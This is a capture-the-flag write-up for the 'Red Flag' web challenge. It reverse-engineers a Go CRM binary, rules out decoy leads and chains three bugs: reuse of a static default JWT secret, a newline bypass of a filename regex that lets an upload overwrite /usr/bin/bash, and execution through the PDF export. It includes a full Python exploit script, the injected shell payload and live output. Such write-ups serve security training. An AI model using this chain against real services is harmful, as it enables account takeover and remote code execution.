---
title: "Red Flag -- web"
date: "2026-05-30"
---

# Red Flag | web | 940 pts

**Flag:** `grey{f0und_th3_r34l_fl4g_1n_th3_s34_0f_r3d_fl4g5_251f7d0d033afee8_ea785e5a-4114-4001-9bd9-a68232bdebb0}`

## Challenge

A Go/gin "CRM" web application ships as a static Linux binary (`/crm`, go1.24, Alpine,
runs as `appuser` uid 1000). An entrypoint script `install-flag.sh` does:

```sh
FLAG_FILE="/flag-$(tr -dc 'a-f0-9' < /dev/urandom | head -c 20).txt"
echo "$FLAG" > "$FLAG_FILE"
chmod 0444 "$FLAG_FILE"
unset FLAG
chmod go-w /
```

So the flag is at a random-named path like `/flag-5d05cb53a46d5d175a33.txt` (world-readable
once you know the name), `/` is mode 0755 (listable by any user), and `FLAG` is gone from
the environment before the Go binary starts. The naive framing is "leak the unguessable
filename and then read it." That framing is the trap the challenge is named for.

Connection: `http://<host>:34367` (operator-launched frp instance, time-limited).

## Recon

**Handout:** `dist-red_flag/`: `docker-compose.yml`, `start.sh`, `red_flag_image.tar.gz`
(`red_flag:latest`). The compose sets only the `FLAG` env var -- no `JWT_SECRET`,
no `ADMIN_API_KEY`, nothing else.

**Binary triage (`/crm`):** static Go ELF, pclntab intact with 18001 function names
(gopclntab -- extractable without source). Key routes inferred from pclntab + capstone
disassembly via the `godis.py` helper:

| Route | Notes |
|---|---|
| `POST /api/auth/login` | email + bcrypt password -> HS256 JWT |
| `POST /api/auth/register` | returns 403 (disabled) |
| `POST /api/auth/forgot-password` | deterministic reset token |
| `GET /api/auth/me` | return current JWT principal |
| `POST /api/files/upload` | multipart; sanitizes filename; saves under `/uploads/<uid>/` |
| `GET /api/files/download` | `?file=<path>` -> os.ReadFile traversal (no sanitization) |
| `POST /api/reports/export` | admin-gated; PDF branch: exec.Command("bash","-c",...) |
| `GET /api/debug/info` (code only) | only registered under APP_ENV=development -> 404 in prod |

**`install-flag.sh` key details:**
- Flag file owned by root, mode 0444 (world-readable -- appuser can read IF it knows the name).
- `/` chmod go-w (0755, drwxr-xr-x) -- listable+traversable by appuser but not writable.
- The decoy `/usr/bin/bash` is a 758-byte copy of `/etc/passwd` (ENOEXEC), owned by
  **appuser** (uid 1000), mode **0755** (owner-writable, executable bit set).

**RE tooling used:** `solve/godis.py` -- a standalone gopclntab resolver + capstone
disassembler + xref searcher (`funcs|dis|xref <name>`). Used to:
- Dump all 18001 pclntab function names and locate handlers.
- Disassemble `UploadFile` to find the sanitizer opcode that embeds a 4-byte obfuscated
  regex literal.
- Run zero-callers xref: confirmed no app code ever calls `os.ReadDir`, `Readdir`,
  `filepath.Glob`, `filepath.Walk`, `filepath.WalkDir`, `os.Stat`, or
  `http.FileServer`. gin's `Static("/static","./static")` uses a neutered `onlyFilesFS`
  (Open-only, no Readdir). `c.File` in ExportReport serves only server-generated
  `/tmp/crm_report_*` paths.

## Vulnerability / key insight

The challenge plants a sea of red herrings and the first job is to rule them out
conclusively before pivoting to the real path.

### Dead ends (confirmed by disasm xref + live tests -- do not re-explore)

1. **`/api/debug/info` / `/api/debug/health`:** only registered when `APP_ENV=development`.
   Returns 404 in production. (An earlier README iteration had this as a "prime lead" --
   it was wrong.)

2. **No directory-listing primitive.** Xref of the `/crm` binary shows zero application
   callers of any listing API. `GET /api/files/download` does `os.ReadFile` (not ReadDir)
   and returns EISDIR on a directory path -- a generic error, not a listing.
   **Lesson: if "leak the random filename" has no listing path, stop hunting and pivot to
   code-exec, which can run the glob for you.**

3. **`/proc/1/environ`:** `install-flag.sh` runs `unset FLAG` before exec. The Go process
   inherits a clean environment; traversal to `/proc/1/environ` returns nothing useful.

4. **SSTI (`/email-templates/:id/preview`, text/template):** data passed to the template is
   `map[string]string`, FuncMap is string-only. Cannot call methods or access the
   filesystem through it.

5. **SQLi in ExportReport** (`fmt.Sprintf`-built SQL): the SQLite driver is
   `modernc.org/sqlite`, which ships without the `fsdir` / `readfile` extension -- no
   way to list or read files through SQL.

6. **Password-reset token:** deterministic but the reset endpoint replies "already used"
   (token consumed at container start). Also irrelevant given the cross-instance JWT path.

7. **ExportReport command injection:** the `exec.Command("bash","-c",<wkhtmltopdf cmd>)`
   call in the PDF branch is real -- but before the RE breakthrough was understood, the
   `bash` at `/usr/bin/bash` was identified as the ENOEXEC 758-byte `/etc/passwd` copy.
   An early injection attempt hit ENOEXEC. The decoy looks like a dead end. It is not.

### The three composing vulnerabilities

**A. Static JWT secret (auth bypass)**

The JWT is HS256. The config reads the signing key via `os.Getenv("JWT_SECRET")` with a
baked fallback default. The handout `docker-compose.yml` sets only `FLAG` -- `JWT_SECRET`
is never overridden, so every deployed instance uses the same default secret. Admin login
is impossible remotely (seed sets admin password to a `randomHex()` string), and
`POST /api/auth/register` returns 403. But: spin up a local helper instance, inject a
known bcrypt hash for `admin@crm.local` / `Passw0rd!` directly into its SQLite DB, log in
to mint a valid HS256 admin JWT, then reuse that token against the remote -- it validates
because both instances share the same secret.

Cross-instance reuse was proven offline: a token minted on helper :34380 was accepted by a
separate fresh `red_flag:latest` container on :34381. `X-Admin-Key: CRM-ADMIN-2024-XKEY`
(the default `ADMIN_API_KEY`) provides an additional admin-gating fallback on
`POST /api/reports/export`.

**B. Filename sanitizer bypass via RE2 newline blindness (arbitrary write)**

`POST /api/files/upload` sanitizes the `filename` form field with:

```go
name = regexp.MustCompile(`^.*/`).ReplaceAllString(name, "")
```

The intent is "strip everything up to and including the last slash" (basename extraction).
In Go's RE2 engine, two properties interact:

- `.` (dot) does NOT match `\n` (newline). The `(?s)` / `DOTALL` flag does not apply by
  default; RE2 `.` is strictly any character EXCEPT newline.
- `^` anchors to start-of-text only (not start-of-line). There is no multiline mode.

So the pattern `^.*/` requires: from the very start of the string, match zero-or-more
non-newline characters, then a literal `/`. If the string **starts with a newline**, the
`^` matches at position 0 but the first character (`\n`) does not match `.`, so
`^.*/` matches zero characters. `ReplaceAllString` with a zero-length match replaces
nothing -- the `../` sequences survive intact.

The path actually written is `filepath.Join(uploadDir+"/"+uid, name)` followed by
`filepath.Clean`, which collapses all `../` traversal. So:

```
filename = "A\n" + "../" * 8 + "usr/bin/bash"
```

...resolves to `/usr/bin/bash`.

The regex was obfuscated in the binary: the literal was stored XOR-encoded as 4 bytes
(`6c 49 78 15` at `mov dword[rsp+0x1c],0x1578496c`). Deobfuscated by the
`MustRevealRegexp` scheme:
`out[i] = obf[i] ^ ((i*17 + 0x1f) & 0xff) ^ keytab[i % 8]`
with keytab `2d 57 13 68 41 22 7a 19`, yielding the string `^.*/`.

`gin.SaveUploadedFile` opens the destination with `os.Create`, which is `O_WRONLY |
O_CREATE | O_TRUNC`. On an EXISTING file, `O_TRUNC` truncates the content but does NOT
reset the file mode. The decoy `/usr/bin/bash` is owned by appuser, mode 0755
(owner-writable, world-executable) -- after `os.Create`+write, the new content (our
`#!/bin/sh` script) keeps the 0755 mode and remains executable.

**General technique:** whenever a web endpoint sanitizes a filename with a regex that uses
`.` or `^/$`, check whether the regex engine allows newline passthrough. A leading `\n`
or embedded `\n` can silently defeat `.`-based patterns. This applies to any language
whose regex engine distinguishes `.` from `[\s\S]` by default (Python `re`, Go RE2,
Java, etc.).

**C. RCE via export PDF branch**

`POST /api/reports/export {"type":"deals","format":"pdf"}` (admin-only) runs:

```go
exec.Command("bash", "-c", <wkhtmltopdf command string>).Run()
```

After step B, `/usr/bin/bash` is our script. The exported PDF path does not exist so the
response is a 404 -- but the `exec.Command` already ran; the subprocess exits normally.
Our script:

```sh
#!/bin/sh
{ echo "id=$(id)"; echo '=== / ==='; ls -la /;
  echo '=== FLAG ==='; cat /flag-*.txt 2>/dev/null; cat /flag*.txt 2>/dev/null; } \
> /tmp/rf_out 2>&1
```

The shell glob `cat /flag-*.txt` expands on the remote box -- we never need to know the
random filename in advance. `/tmp` is mode 1777, writable by appuser.

**D. Exfil via download traversal**

`GET /api/files/download?file=../../../tmp/rf_out` resolves through:

```go
os.ReadFile("/uploads/" + uid + "/" + file)
```

No sanitization on `file`. Twelve levels of `../` cap at `/`, giving
`os.ReadFile("/tmp/rf_out")`. Status 200 with the flag content.

## Exploitation

### Step 0 -- set up local helper

```sh
docker load < handout/dist-red_flag/red_flag_image.tar.gz
docker run -d --name rf_helper -p 34380:8080 -e FLAG=fake_flag red_flag:latest
# inject known bcrypt for admin@crm.local / Passw0rd!
docker exec rf_helper sqlite3 /app/crm.db \
  "UPDATE users SET password_hash='\$2a\$10\$...' WHERE email='admin@crm.local';"
```

(The exploit script handles token minting automatically via `--helper`.)

### Step 1 -- preflight: confirm cross-instance JWT

```
GET /api/auth/me
Authorization: Bearer <helper-minted token>
```

Expected: 200 with admin principal. If 401, the remote overrides `JWT_SECRET` (chain
fails; but the handout compose confirms it does not).

### Step 2 -- overwrite `/usr/bin/bash`

```
POST /api/files/upload   (multipart/form-data)
Authorization: Bearer <token>

customer_id=1
filename=A\n../../../../../../../../../../usr/bin/bash   <- newline before traversal
file=(our #!/bin/sh script)
```

The RE2 regex `^.*/` sees a `\n` at position 0, `.` cannot match it, the pattern never
fires, `../` survives, `filepath.Join`+`Clean` -> `/usr/bin/bash`. `os.Create` overwrites
the decoy, mode 0755 preserved.

### Step 3 -- trigger RCE

```
POST /api/reports/export
Authorization: Bearer <token>
X-Admin-Key: CRM-ADMIN-2024-XKEY
Content-Type: application/json

{"type":"deals","format":"pdf"}
```

`exec.Command("bash","-c",...)` runs OUR `/usr/bin/bash`. Output -> `/tmp/rf_out`.
Response is 404 (no PDF produced). Expected and harmless.

### Step 4 -- read exfil

```
GET /api/files/download?file=../../../../../../../../../../../../../../tmp/rf_out
Authorization: Bearer <token>
```

Response body contains the id, root listing, and flag content. On the live remote:

```
id=uid=1000(appuser) gid=1000(appuser) groups=1000(appuser)
=== / ===
...
-r--r--r--    1 root     root            43 May 30 14:39 flag-5d05cb53a46d5d175a33.txt
...
=== FLAG ===
grey{f0und_th3_r34l_fl4g_1n_th3_s34_0f_r3d_fl4g5_...}
```

### Full one-shot exploit script

```python
# solve/exploit.py
#!/usr/bin/env python3
"""
Red Flag one-shot exploit.

Chain:
  1. Obtain an admin JWT.  Remote login is impossible (admin pw = random seed),
     so we MINT a token on a local helper instance (admin/Passw0rd!, password hash
     injected into its DB) and REUSE it cross-instance (JWT signed with the static
     baked default secret -> validates on any instance whose deploy doesn't override
     JWT_SECRET; the handout compose only sets FLAG).
  2. UploadFile sanitizer is `regexp.ReplaceAll("^.*/","")` (RE2: '.' != '\n',
     '^' = start-of-text only).  A `filename` form value beginning `A\n../../...`
     has NO '/' before the newline -> regex matches nothing -> '../' survives ->
     filepath.Join + Clean resolves it to /usr/bin/bash.  The decoy /usr/bin/bash
     is owned by appuser, mode 0755; SaveUploadedFile uses os.Create (O_TRUNC keeps
     the existing 0755) -> we overwrite it with our script, still executable.
  3. POST /api/reports/export {"type":..,"format":"pdf"} runs
     exec.Command("bash","-c",...) -> now executes OUR /usr/bin/bash as appuser (RCE).
     Our script globs `cat /flag-*.txt` (no need to know the random name) into /tmp.
  4. GET /api/files/download?file=../../../tmp/<out> (os.ReadFile traversal) reads it.

Usage:
  exploit.py <TARGET_URL> [--helper http://localhost:34380] [--helper-pass Passw0rd!]
             [--token <JWT>]   # skip helper, use a token directly
"""
import sys, argparse, requests, re

OUT = "/tmp/rf_out"   # exfil path inside target (/tmp is 1777)
EVIL = (
    "#!/bin/sh\n"
    "{ echo \"id=$(id)\"; echo '=== / ==='; ls -la /; "
    "echo '=== FLAG ==='; cat /flag-*.txt 2>/dev/null; cat /flag*.txt 2>/dev/null; } "
    f"> {OUT} 2>&1\n"
)
# filename: newline first (so '^.*/' can't match), then climb out of /uploads/<uid>/
BASH_FN = "A\n" + "../" * 8 + "usr/bin/bash"
TRAV = "../" * 12   # traversal prefix for download (caps at /)

def mint_token(helper, pw):
    r = requests.post(f"{helper}/api/auth/login",
                      json={"email": "admin@crm.local", "password": pw}, timeout=15)
    r.raise_for_status()
    return r.json()["token"]

def run(target, token, admin_key="CRM-ADMIN-2024-XKEY"):
    s = requests.Session()
    s.headers["Authorization"] = f"Bearer {token}"
    log = print

    # 0. preflight: does the cross-instance token validate here?  401 => the deploy
    #    uses a non-default JWT_SECRET (the one untestable risk); isolates it from
    #    any upload-parsing problem.
    me = s.get(f"{target}/api/auth/me", timeout=15)
    log(f"[*] /api/auth/me preflight: {me.status_code} {me.text[:120]}")
    if me.status_code == 401:
        log("[!] token rejected -> remote likely overrides JWT_SECRET. STOP: no remote-native auth path.")
        return None

    # 1. overwrite /usr/bin/bash
    log(f"[*] uploading payload -> /usr/bin/bash via newline regex bypass")
    r = s.post(f"{target}/api/files/upload",
               data={"customer_id": "1", "filename": BASH_FN},
               files={"file": ("r.sh", EVIL, "application/octet-stream")},
               timeout=20)
    log(f"    upload: {r.status_code} {r.text[:160]}")

    # 2. trigger RCE via PDF export (admin-gated; we are admin, plus X-Admin-Key fallback)
    got = None
    for rtype in ("deals", "customers", "activity", "pipeline"):
        log(f"[*] triggering exec via export type={rtype} format=pdf")
        s.post(f"{target}/api/reports/export",
               json={"type": rtype, "format": "pdf"},
               headers={"X-Admin-Key": admin_key}, timeout=20)
        # 3. read exfil
        d = s.get(f"{target}/api/files/download", params={"file": TRAV + OUT.lstrip("/")}, timeout=20)
        if d.status_code == 200 and ("grey{" in d.text or "/ ===" in d.text):
            got = d.text
            break
    if got is None:
        log("[!] exfil not produced; last download attempt:")
        log(d.text[:500])
        return None
    log("\n===== EXFIL =====")
    log(got)
    m = re.search(r"grey\{[^}]*\}", got)
    if m:
        log("\n[+] FLAG: " + m.group(0))
        return m.group(0)
    # leak the random flag name even if content empty
    for name in re.findall(r"flag-[0-9a-f]{20}\.txt", got):
        log(f"[+] flag file present: /{name}  (re-read via download if needed)")
    return None

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("target")
    ap.add_argument("--helper", default="http://localhost:34380")
    ap.add_argument("--helper-pass", default="Passw0rd!")
    ap.add_argument("--token", default=None)
    ap.add_argument("--admin-key", default="CRM-ADMIN-2024-XKEY")
    a = ap.parse_args()
    tok = a.token or mint_token(a.helper, a.helper_pass)
    print(f"[*] token: {tok[:40]}... (len {len(tok)})")
    flag = run(a.target.rstrip("/"), tok, a.admin_key)
    sys.exit(0 if flag else 2)
```

**Run it:**

```
python3 solve/exploit.py http://<host>:34367 --helper http://localhost:34380
```

The live remote run (`a06d0056-...challs.nusgreyhats.org:34367`) succeeded first attempt:
auth/me preflight 200, upload overwrote `/usr/bin/bash`, export triggered RCE, download
returned `/flag-5d05cb53a46d5d175a33.txt` content including the flag.

## Flag & lesson

`grey{f0und_th3_r34l_fl4g_1n_th3_s34_0f_r3d_fl4g5_251f7d0d033afee8_ea785e5a-4114-4001-9bd9-a68232bdebb0}`

The challenge is a masterclass in misdirection: every obvious path (debug endpoints,
process environment, SSTI, SQLi, directory listing) is a dead end, and the real chain
requires combining three quiet bugs. The key reusable lessons: (1) when a "leak the random
filename" challenge has provably zero listing primitives in the binary's xref, stop looking
for a listing path and pivot to code-exec -- a shell glob removes the need to know the
name; (2) Go RE2 `.` and `^` are newline-blind, so a `filename` starting with `\n` defeats
any `^.*/`-style basename sanitizer, enabling path traversal to arbitrary write targets;
(3) `os.Create` with `O_TRUNC` preserves the existing file mode on overwrite -- a
world-executable decoy binary owned by the app user is a write-then-exec waiting to
happen; (4) when a Go service has a static baked-default JWT secret that the deployment
never overrides (confirm via the handout compose), admin tokens minted on a local instance
are valid cross-instance, eliminating the need to crack or brute the remote credentials.
